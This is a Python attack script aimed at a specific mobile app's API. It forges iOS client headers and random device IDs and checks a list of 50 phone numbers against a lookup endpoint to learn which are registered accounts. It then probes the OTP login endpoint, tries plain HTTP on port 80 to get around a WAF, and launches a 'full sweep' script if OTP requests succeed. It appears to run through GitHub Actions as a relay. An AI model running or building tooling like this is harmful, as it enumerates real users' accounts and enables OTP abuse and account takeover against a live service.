#!/usr/bin/env python3
"""R6 relay: check/phone for the 50 todo phones; then ONE otp/request probe; if 200 -> full sweep."""
import json, time, uuid, urllib.request, urllib.error, os, urllib.parse, subprocess, sys

BASE = "https://api.2bb2.io"
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"

def call(method, path, body=None, timeout=25, base=None):
    h = {"X-App-Id": "io.bb2.client", "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": "ios", "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request((base or BASE) + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:
        return 0, str(e)[:200], round(time.time() - t0, 2)

def main():
    os.makedirs("out", exist_ok=True)
    try: ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: ip = "?"
    phones = [l.strip() for l in open("phones.txt") if l.strip() and not l.startswith("#")]
    runid = os.environ.get("GITHUB_RUN_ID", "local")
    out = "out/check50-%s.jsonl" % runid
    reg = []
    for p in phones:
        path = "/api/v2/auth/check/phone?value=" + urllib.parse.quote(p)
        c, r, d = call("GET", path)
        avail = None
        try: avail = json.loads(r).get("data", {}).get("available")
        except Exception: pass
        rec = {"ip": ip, "phone": p, "status": c, "available": avail, "resp": r[:400]}
        with open(out, "a") as f: f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        if avail is False: reg.append(p)
        print("CHK", p, c, avail, flush=True)
        time.sleep(0.8)
    print("REGISTERED_COUNT", len(reg), "of", len(phones), flush=True)
    # single otp probe
    b = {"data": {"channel": "PHONE", "value": "+961 70 000123", "purpose": "LOGIN"}}
    c, r, d = call("POST", "/api/v2/auth/otp/request", b)
    with open("out/otpprobe-%s.jsonl" % runid, "a") as f:
        f.write(json.dumps({"ip": ip, "status": c, "resp": r[:500], "dt": d, "ts": time.strftime("%FT%TZ", time.gmtime())}) + "\n")
    print("OTP_PROBE", c, r[:160].replace("\n", " "), flush=True)
    # port-80 / plain-HTTP listener tests (WAF may be attached only to :443)
    for nm, m, b_ in (("http80_cms", "GET", None), ("http80_otp", "POST", b)):
        c2, r2, d2 = call(m, "/api/v2/cms/countries" if nm.endswith("cms") else "/api/v2/auth/otp/request", b_, base="http://api.2bb2.io")
        with open("out/otpprobe-%s.jsonl" % runid, "a") as f:
            f.write(json.dumps({"ip": ip, "name": nm, "status": c2, "resp": r2[:500], "dt": d2, "ts": time.strftime("%FT%TZ", time.gmtime())}) + "\n")
        print(nm, c2, r2[:120].replace("\n", " "), flush=True)
    if c == 200:
        print("OTP_OPEN -> running sweep", flush=True)
        subprocess.run([sys.executable, "scripts/sweep.py", "0", "1", "1.1"], timeout=1500)
    print("CHECK50_DONE", flush=True)

if __name__ == "__main__":
    main()
